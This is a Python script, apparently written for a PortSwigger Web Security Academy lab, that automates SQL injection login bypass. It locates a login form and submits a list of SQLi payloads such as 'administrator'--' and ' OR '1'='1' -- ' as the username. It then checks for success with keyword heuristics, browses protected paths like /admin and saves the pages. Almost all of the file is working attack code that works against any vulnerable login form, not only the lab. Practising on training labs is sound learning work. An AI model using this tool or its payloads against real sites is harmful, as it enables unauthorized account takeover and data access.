#!/usr/bin/env python3
"""
Sajjad_Autopy.py
Autopy — Web Application Automation Challenge
Target: PortSwigger Web Security Academy - SQLi login bypass lab

Usage examples:
    python Sajjad_Autopy.py --lab-url "https://<your-instance>.web-security-academy.net" --login-path "/my-account" --verbose
    python Sajjad_Autopy.py --lab-url "https://<your-instance>.web-security-academy.net" --username-field username --password-field password
"""
import argparse
import sys
import requests
from urllib.parse import urljoin
from bs4 import BeautifulSoup

# SQLi payloads to try (small curated list for the login-bypass lab)
SQLI_PAYLOADS = [
    "administrator'--",
    "administrator' --",
    "administrator' #",
    "admin' OR '1'='1",
    "admin' OR 1=1--",
    "' OR '1'='1' -- ",
    "' OR '1'='1' #",
]

HEADERS = {"User-Agent": "AutopyDemo/1.0 (Sajjad)"}


def get_best_form(soup):
    """Return the most likely login form (one containing a password input)."""
    forms = soup.find_all("form")
    for form in forms:
        if form.find("input", {"type": "password"}):
            return form
    return forms[0] if forms else None


def parse_form(form, base_url):
    """
    Parse form inputs and return:
      (form_action_url, method, base_hidden_data, username_field_name, password_field_name)
    Hidden inputs are captured into base_hidden_data.
    """
    action = form.get("action") or ""
    method = (form.get("method") or "get").lower()
    form_url = urljoin(base_url, action)
    inputs = form.find_all("input")
    data = {}
    username_field = None
    password_field = None
    for inp in inputs:
        name = inp.get("name")
        if not name:
            continue
        itype = (inp.get("type") or "text").lower()
        if itype == "password":
            password_field = name
        elif itype in ("text", "email", "search", "tel", "username"):
            # guess username/email fields
            if username_field is None:
                username_field = name
        elif itype == "hidden":
            data[name] = inp.get("value", "")
    return form_url, method, data, username_field, password_field


def try_payload(session, form_url, method, base_data, user_field, pass_field, payload):
    """
    Attempt to submit the form with payload in the username field and a dummy password.
    Returns (success_bool, response_or_error)
    """
    data = base_data.copy()
    data[user_field] = payload
    data[pass_field] = "x"
    try:
        if method == "post":
            r = session.post(form_url, data=data, allow_redirects=True, timeout=12)
        else:
            r = session.get(form_url, params=data, allow_redirects=True, timeout=12)
    except Exception as e:
        return False, f"Request failed: {e}"
    # Heuristic checks for successful login:
    #  - redirect occurred (r.history)
    #  - page contains indicative words (logout, administrator, my account, dashboard, flag)
    text = r.text.lower() if hasattr(r, "text") else ""
    if getattr(r, "history", None) and len(r.history) > 0:
        return True, r
    if any(k in text for k in ("logout", "log out", "welcome", "administrator", "flag", "my account", "dashboard")):
        return True, r
    return False, r


def main():
    parser = argparse.ArgumentParser(description="Autopy automation script (SQLi login bypass demo).")
    parser.add_argument("--lab-url", required=True, help="Base URL of the lab (e.g. https://<id>.web-security-academy.net)")
    parser.add_argument("--login-path", default=None, help="Specific login path (e.g. /my-account or /login)")
    parser.add_argument("--username-field", default=None, help="Force username field name (optional)")
    parser.add_argument("--password-field", default=None, help="Force password field name (optional)")
    parser.add_argument("--protected-paths", nargs="*", default=["/admin", "/administrator", "/my-account", "/account", "/dashboard"],
                        help="Paths to try after login to detect protected content")
    parser.add_argument("--verbose", action="store_true")
    args = parser.parse_args()

    base = args.lab_url.rstrip("/") + "/"
    session = requests.Session()
    session.headers.update(HEADERS)

    # choose starting page (either provided login path or base)
    start_url = urljoin(base, args.login_path) if args.login_path else base
    print(f"[*] Fetching: {start_url}")
    try:
        r = session.get(start_url, timeout=12)
    except Exception as e:
        print("[!] Could not fetch start URL:", e)
        sys.exit(2)

    soup = BeautifulSoup(r.text, "html.parser")
    form = get_best_form(soup)
    if not form:
        # try a few common login paths
        print("[!] No form found on start page — trying common login paths...")
        for p in ["/my-account", "/login", "/signin", "/auth/login", "/user/login"]:
            try:
                rp = session.get(urljoin(base, p), timeout=8)
                if rp.status_code < 400:
                    soup2 = BeautifulSoup(rp.text, "html.parser")
                    form = get_best_form(soup2)
                    if form:
                        r = rp
                        break
            except Exception:
                continue
        if not form:
            print("[!] Could not locate a login form automatically. Use --login-path or inspect the page.")
            sys.exit(3)

    form_url, method, base_data, user_field, pass_field = parse_form(form, r.url)

    # Use CLI overrides if provided
    if args.username_field:
        user_field = args.username_field
    if args.password_field:
        pass_field = args.password_field

    # Ensure sensible defaults if detection failed
    if not user_field:
        user_field = "username"
    if not pass_field:
        pass_field = "password"

    print("[*] Form action:", form_url)
    print("[*] Method:", method.upper(), "username field:", user_field, "password field:", pass_field)
    print("[*] Hidden fields included:", list(base_data.keys()))

    # Try payloads
    for payload in SQLI_PAYLOADS:
        print("[+] Trying payload:", payload)
        success, resp = try_payload(session, form_url, method, base_data, user_field, pass_field, payload)
        if success:
            print("[✅] Success with payload:", payload)
            # Save response HTML as proof
            try:
                with open("autopy_output.html", "wb") as fh:
                    fh.write(resp.content if hasattr(resp, "content") else str(resp).encode())
                print("[+] Saved autopy_output.html")
            except Exception as e:
                print("[!] Could not save autopy_output.html:", e)
            # Try protected pages for stronger proof
            for p in args.protected_paths:
                prot = urljoin(base, p)
                try:
                    r2 = session.get(prot, timeout=8)
                    if r2.status_code < 400 and any(k in r2.text.lower() for k in ("administrator", "logout", "flag", "my account", "dashboard")):
                        with open("protected_page.html", "wb") as fh:
                            fh.write(r2.content)
                        print("[+] Accessed protected page:", prot)
                        break
                except Exception:
                    continue
            print("[*] Done — script exiting with success.")
            sys.exit(0)
        else:
            if args.verbose:
                if hasattr(resp, "status_code"):
                    print("[-] No success. status=", resp.status_code)
                else:
                    print("[-] No success. resp=", resp)
    print("[✖] All payloads tried — no success detected by heuristics.")
    print("If the site uses JS-based tokens or more advanced protections, we may need a Selenium version.")
    sys.exit(1)


if __name__ == "__main__":
    main()
